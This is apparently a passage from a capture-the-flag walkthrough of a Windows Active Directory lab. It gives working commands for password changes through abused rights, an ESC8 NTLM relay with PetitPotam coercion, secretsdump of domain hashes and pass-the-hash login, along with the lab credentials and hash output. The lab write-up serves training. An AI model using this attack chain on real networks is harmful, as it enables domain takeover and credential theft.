|_ssl-date: 2026-12-21T13:41:28+00:00; +1s from scanner time.
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49840/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49841/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49853/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49867/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49879/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=12/21%OT=53%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B292C8A%P=x86_64-pc-linux-gnu)
SEQ(SP=101%GCD=1%ISR=10F%TI=I%TS=A)
SEQ(SP=104%GCD=1%ISR=105%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.017 days (since Mon Dec 21 13:17:32 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC1; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 55651/tcp): CLEAN (Timeout)
|   Check 2 (port 13750/tcp): CLEAN (Timeout)
|   Check 3 (port 41150/udp): CLEAN (Timeout)
|   Check 4 (port 25966/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
|_clock-skew: mean: 2s, deviation: 1s, median: 1s
| smb2-time: 
|   date: 2026-12-21T13:40:50
|_  start_date: N/A

TRACEROUTE (using port 53/tcp)
HOP RTT       ADDRESS
1   187.95 ms 10.200.0.1
2   ...
3   191.67 ms 10.1.169.157

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Dec 21 13:41:30 2026 -- 1 IP address (1 host up) scanned in 114.61 seconds
```

#### Nexus HTTP

![Nexus HTTP - Dismay walkthrough, screenshot 5](image-5.png){: width="1920" height="915" }

#### Nexus SMB

![Nexus SMB - Dismay walkthrough, screenshot 6](image-4.png){: width="945" height="354" }

#### Nexus RDP

##### We got RDP access let's access it.

![We got RDP access let's access it - Dismay walkthrough, screenshot 7](image-6.png){: width="945" height="133" }

```
xfreerdp3 /v:10.1.243.164:3389 /u:'xiao.ge' /p:'AmBZATVjnH4qo8H4' /cert:ignore
```

![We got RDP access let's access it - Dismay walkthrough, screenshot 8](image-7.png){: width="938" height="300" }

![We got RDP access let's access it - Dismay walkthrough, screenshot 9](image-8.png){: width="1035" height="803" }

##### In the Recycle bin found something

![In the Recycle bin found something - Dismay walkthrough, screenshot 10](image-9.png){: width="1033" height="805" }

##### Restoring all files

![Restoring all files - Dismay walkthrough, screenshot 11](image-10.png){: width="1034" height="758" }

##### Enumerating all files

Found Potential users

![Enumerating all files - Dismay walkthrough, screenshot 12](image-15.png){: width="939" height="766" }

Found Potential user and password

![Enumerating all files - Dismay walkthrough, screenshot 13](image-16.png){: width="1023" height="794" }

Found important Detials

![Enumerating all files - Dismay walkthrough, screenshot 14](image-17.png){: width="1031" height="801" }

There is a zip file which is password protected.

![Enumerating all files - Dismay walkthrough, screenshot 15](image-11.png){: width="1032" height="754" }

We need to exfilterate all files from `Nexus` to my local machine. Previously we got shares access which we have `read` access, let's copy those files on the shares and then dump all data via `smbclient`.

Found all shares location. I will use `WsusContent` share for downloading the files.

![Enumerating all files - Dismay walkthrough, screenshot 16](image-12.png){: width="1034" height="798" }

Successfully pasted the files in `WsusContent` share.

![Enumerating all files - Dismay walkthrough, screenshot 17](image-13.png){: width="1016" height="734" }

Downloading the files in Kali Linux

![Enumerating all files - Dismay walkthrough, screenshot 18](image-14.png){: width="700" height="246" }

![Enumerating all files - Dismay walkthrough, screenshot 19](image-18.png){: width="962" height="240" }

##### Unzipping the 7zip file.

![Unzipping the 7zip file - Dismay walkthrough, screenshot 20](image-19.png){: width="861" height="415" }

Newbie me i thought `zip2john` will work but `7z2john` saves the day.

![Unzipping the 7zip file - Dismay walkthrough, screenshot 21](image-20.png){: width="952" height="258" }

![Unzipping the 7zip file - Dismay walkthrough, screenshot 22](image-21.png){: width="968" height="209" }

Failed - Pushed for further if no attack works we will try again.

![Unzipping the 7zip file - Dismay walkthrough, screenshot 23](image-22.png){: width="765" height="236" }

##### Let's move on with the Credentials 

Password

![Let's move on with the Credentials - Dismay walkthrough, screenshot 24](image-16.png){: width="1023" height="794" }

Users

![Let's move on with the Credentials - Dismay walkthrough, screenshot 25](image-24.png){: width="1374" height="469" }

Updated User list.

![Let's move on with the Credentials - Dismay walkthrough, screenshot 26](image-23.png){: width="626" height="119" }

##### Password Spraying

Slight change i made a mistake and typed `marcus.v` instead it was `v.marcus`.

![Password Spraying - Dismay walkthrough, screenshot 27](image-25.png){: width="840" height="40" }

Didn't work.

![Password Spraying - Dismay walkthrough, screenshot 28](image-26.png){: width="955" height="891" }

##### Let's move on to the cracking zip file

Rockyou.txt failed let's try the used password we encountered till now.

We got the password for the zip file.

![Let's move on to the cracking zip file - Dismay walkthrough, screenshot 29](image-27.png){: width="948" height="327" }

![Let's move on to the cracking zip file - Dismay walkthrough, screenshot 30](image-28.png){: width="704" height="449" }

![Let's move on to the cracking zip file - Dismay walkthrough, screenshot 31](image-29.png){: width="696" height="188" }

![Let's move on to the cracking zip file - Dismay walkthrough, screenshot 32](image-31.png){: width="902" height="683" }

#### here we got the following

```
user: guy.rookie, svc_scanner
pass: O0Aco9FQJQ
```

![here we got the following - Dismay walkthrough, screenshot 33](image-30.png){: width="737" height="539" }

BOOOOM!!! now we have confirmed credentials on DC2 and DC1

![here we got the following - Dismay walkthrough, screenshot 34](image-32.png){: width="950" height="266" }

![here we got the following - Dismay walkthrough, screenshot 35](image-33.png){: width="947" height="163" }

### Bloodhound Enumeration DC2 and DC2

DC2 = ```bloodhound-python -u 'guy.rookie' -p 'O0Aco9FQJQ' -d 'dismay.hsm' -ns 10.1.129.178 -c ALL --zip --dns-tcp```

![Bloodhound Enumeration DC2 and DC2 - Dismay walkthrough, screenshot 36](image-34.png){: width="945" height="442" }

DC1 = ```bloodhound-python -u 'guy.rookie' -p 'O0Aco9FQJQ' -d 'dismay.hsm' -ns 10.1.169.157 -c ALL --zip --dns-tcp```

![Bloodhound Enumeration DC2 and DC2 - Dismay walkthrough, screenshot 37](image-35.png){: width="1017" height="436" }

#### `Guy.Rookie` has `ForcePasswordChange` rights over `Jena.Yamazaki`.

![Guy.Rookie has ForcePasswordChange rights over Jena.Yamazaki - Dismay walkthrough, screenshot 38](image-36.png){: width="1603" height="750" }

##### I will Change the user's password on both DC.

DC2

``` net rpc password "jena.yamazaki" "newP@ssword2022" -U "dismay.hsm"/"guy.rookie"%"O0Aco9FQJQ" -S 10.1.129.178 ```

![I will Change the user's password on both DC - Dismay walkthrough, screenshot 39](image-37.png){: width="942" height="138" }

DC1

```net rpc password "jena.yamazaki" "newP@ssword2022" -U "dismay.hsm"/"guy.rookie"%"O0Aco9FQJQ" -S 10.1.169.157```

![I will Change the user's password on both DC - Dismay walkthrough, screenshot 40](image-38.png){: width="940" height="115" }

#### `Jena.Yamazaki` has `GenericAll` rights over `Mike.Silver`.

![Jena.Yamazaki has GenericAll rights over Mike.Silver - Dismay walkthrough, screenshot 41](image-39.png){: width="1612" height="688" }

We got with 2 options:
* [ ] Targetted Kerberoasting
* [ ] Force Password Change

##### Targetted Kerberoasting

DC2

```targetedKerberoast -v -d 'DC2.dismay.hsm' -u 'guy.rookie' -p 'O0Aco9FQJQ'```

![Targetted Kerberoasting - Dismay walkthrough, screenshot 42](image-41.png){: width="936" height="424" }

DC1

```targetedKerberoast -v -d 'DC1.dismay.hsm' -u 'guy.rookie' -p 'O0Aco9FQJQ'```

![Targetted Kerberoasting - Dismay walkthrough, screenshot 43](image-40.png){: width="936" height="414" }

Targetted Kerberoasting Failed

##### Force Password Change was Successful

DC2

```net rpc password "mike.silver" "newP@ssword2022" -U "dismay.hsm"/"jena.yamazaki"%"newP@ssword2022" -S 10.1.129.178```

![Force Password Change was Successful - Dismay walkthrough, screenshot 44](image-43.png){: width="936" height="148" }

DC1

```net rpc password "mike.silver" "newP@ssword2022" -U "dismay.hsm"/"jena.yamazaki"%"newP@ssword2022" -S 10.1.169.157```

![Force Password Change was Successful - Dismay walkthrough, screenshot 45](image-42.png){: width="936" height="124" }

#### `Mike.Silver` has `AddMember` rights over `Shares_operators` group.

![Mike.Silver has AddMember rights over Shares_operators group - Dismay walkthrough, screenshot 46](image-44.png){: width="1608" height="747" }

As we can see there is no member in this group, so we add ourself in the group.

![Mike.Silver has AddMember rights over Shares_operators group - Dismay walkthrough, screenshot 47](image-45.png){: width="763" height="692" }

##### Adding ourself to the group

DC2

```net rpc group addmem "SHARES_OPERATORS" "mike.silver" -U "dismay.hsm"/"mike.silver"%"newP@ssword2022" -S 10.1.129.178```

![Adding ourself to the group - Dismay walkthrough, screenshot 48](image-46.png){: width="948" height="150" }

![Adding ourself to the group - Dismay walkthrough, screenshot 49](image-48.png){: width="955" height="104" }

DC1

![Adding ourself to the group - Dismay walkthrough, screenshot 50](image-47.png){: width="942" height="117" }

![Adding ourself to the group - Dismay walkthrough, screenshot 51](image-49.png){: width="955" height="104" }

### Found Certificate Attacks

Server is vulnerable to ESC8 Certificate Attack.

For reference: [ESC8 Certificate Attack](https://www.hackingarticles.in/adcs-esc8-ntlm-relay-to-ad-cs-http-endpoints/)

```certipy-ad find -u 'mike.silver@dismay.hsm' -p newP@ssword2022 -dc-ip 10.1.169.157 -vulnerable -enabled```

![Found Certificate Attacks - Dismay walkthrough, screenshot 52](image-52.png){: width="965" height="439" }

![Found Certificate Attacks - Dismay walkthrough, screenshot 53](image-51.png){: width="916" height="628" }

#### Starting Certipy Relay

```impacket-ntlmrelayx -t http://10.1.129.178/certsrv/certfnsh.asp -smb2support --adcs --template DomainController```

![Starting Certipy Relay - Dismay walkthrough, screenshot 54](image-54.png){: width="953" height="544" }

```python3 PetitPotam.py  -u guy.rookie -p O0Aco9FQJQ 10.200.148.62 10.1.169.157```

![Starting Certipy Relay - Dismay walkthrough, screenshot 55](image-53.png){: width="964" height="648" }

![Starting Certipy Relay - Dismay walkthrough, screenshot 56](image-55.png){: width="945" height="356" }

![Starting Certipy Relay - Dismay walkthrough, screenshot 57](image-56.png){: width="941" height="150" }

dc1$ creds found

![Starting Certipy Relay - Dismay walkthrough, screenshot 58](image-57.png){: width="926" height="273" }

Ldap shell using certipy-ad

![Starting Certipy Relay - Dismay walkthrough, screenshot 59](image-58.png){: width="795" height="302" }

Bloodhound

![Starting Certipy Relay - Dismay walkthrough, screenshot 60](image-59.png){: width="1623" height="677" }

Secrets dumps via Impacket-SecretDumps

```
┌──(root㉿kali)-[/home/…/hacksmart/Dismay/DC1/PetitPotam]
└─# impacket-secretsdump 'dismay.hsm'/'dc1$'@10.1.169.157 -hashes ':daacb5547e9ddaf26d17ceff008ec485'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:b20bd68c786d847c122ed2b1e8ab60b0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:746e5739a93cf20f26f6952227a3c321:::
dismay.hsm\mike.silver:1108:aad3b435b51404eeaad3b435b51404ee:fb54d1c05e301e024800c6ad99fe9b45:::
dismay.hsm\wang.kali:1109:aad3b435b51404eeaad3b435b51404ee:3c96bcb2622d45fc301fd72ba3004dd9:::
dismay.hsm\nadia.robin:1110:aad3b435b51404eeaad3b435b51404ee:bd0ff5e06c9ccec992bb8f96d986effb:::
dismay.hsm\jena.yamazaki:1111:aad3b435b51404eeaad3b435b51404ee:fb54d1c05e301e024800c6ad99fe9b45:::
dismay.hsm\guy.rookie:1112:aad3b435b51404eeaad3b435b51404ee:bfbb44b71a8f029be27d12097fe84d0b:::
DC1$:1000:aad3b435b51404eeaad3b435b51404ee:daacb5547e9ddaf26d17ceff008ec485:::
DC2$:1114:aad3b435b51404eeaad3b435b51404ee:3d5bd7261d7f12ec3cbaa7b54fb6a188:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:1967ef2ca07699ad25d1cd876037987e0e5afafd1d382d94d619ea42701007e4
Administrator:aes128-cts-hmac-sha1-96:1902fb174bd31774a9fa2cf7ad9246e4
Administrator:des-cbc-md5:f2f84f0b13a11f20
krbtgt:aes256-cts-hmac-sha1-96:724d78f497efe782bb98bcbc274545692df9967281d81422835140e0b0e64406
krbtgt:aes128-cts-hmac-sha1-96:5fdf66f8be1aa88afbc45f59455c285a
krbtgt:des-cbc-md5:49c7da376e512c13
dismay.hsm\mike.silver:aes256-cts-hmac-sha1-96:55fb94d62073a4fcd2428dfd6974223ee3a07f683f9bba113cd65853cd7527f2
dismay.hsm\mike.silver:aes128-cts-hmac-sha1-96:06c35ef75bf18a5f50301d669401b9a4
dismay.hsm\mike.silver:des-cbc-md5:ce79dcd01c1aa783
dismay.hsm\wang.kali:aes256-cts-hmac-sha1-96:b900a1896c92240025b1ed558dc5eeb2fd42a6ef58e11d55a50a054c197dca42
dismay.hsm\wang.kali:aes128-cts-hmac-sha1-96:f0dae3685b840c9bdaffa62a908c832a
dismay.hsm\wang.kali:des-cbc-md5:ba0443c25e9decf8
dismay.hsm\nadia.robin:aes256-cts-hmac-sha1-96:b8c2a01ac6a5277a997f4df80171775b6464799a8e64e04eef33fd66fd0a8064
dismay.hsm\nadia.robin:aes128-cts-hmac-sha1-96:9d3edb3f1b741874c009adc57a6020ae
dismay.hsm\nadia.robin:des-cbc-md5:833e83806b8c891a
dismay.hsm\jena.yamazaki:aes256-cts-hmac-sha1-96:3291067c27d6f688b0de024182c43ded0662d52e0a308e2454c38df4c7165cb1
dismay.hsm\jena.yamazaki:aes128-cts-hmac-sha1-96:0b437a550e9f3ed797f5e00d387f490d
dismay.hsm\jena.yamazaki:des-cbc-md5:bcb5ba3462677fa2
dismay.hsm\guy.rookie:aes256-cts-hmac-sha1-96:90f2a550624cc8ea7a57b94e1de18b31cb8b9279175515415a6095a646dd4e4b
dismay.hsm\guy.rookie:aes128-cts-hmac-sha1-96:33b5731de9e30cf521cb7e1308ef79f4
dismay.hsm\guy.rookie:des-cbc-md5:452637490e0db53e
DC1$:aes256-cts-hmac-sha1-96:2ff10652afc3b96944571158cdd7bb146a9a64ec4bee5524615874348e2a125c
DC1$:aes128-cts-hmac-sha1-96:4f0fc0bde9da60993a52e26fe7a5e6ea
DC1$:des-cbc-md5:19929d0e4fc12915
DC2$:aes256-cts-hmac-sha1-96:88bbf66a90b61618da044a56f88ad142295034c8210f57040210761dcaa94f8e
DC2$:aes128-cts-hmac-sha1-96:d55e6c383c6b8c455cbaf8a3d9bd6448
DC2$:des-cbc-md5:2f5d0191671ad61c
[*] Cleaning up...
```

Admin Credentials Found

![Starting Certipy Relay - Dismay walkthrough, screenshot 61](image-60.png){: width="949" height="258" }

```evil-winrm -i 10.1.169.157 -u Administrator -H 'b20bd68c786d847c122ed2b1e8ab60b0'```

![Starting Certipy Relay - Dismay walkthrough, screenshot 62](image-61.png){: width="947" height="293" }

User.txt

![Starting Certipy Relay - Dismay walkthrough, screenshot 63](image-62.png){: width="516" height="231" }

![Starting Certipy Relay - Dismay walkthrough, screenshot 64](image-63.png)

Root is in DC2

![Starting Certipy Relay - Dismay walkthrough, screenshot 65](image-65.png){: width="943" height="268" }

![Starting Certipy Relay - Dismay walkthrough, screenshot 66](image-64.png){: width="622" height="351" }

![Starting Certipy Relay - Dismay walkthrough, screenshot 67](image-66.png){: width="705" height="300" }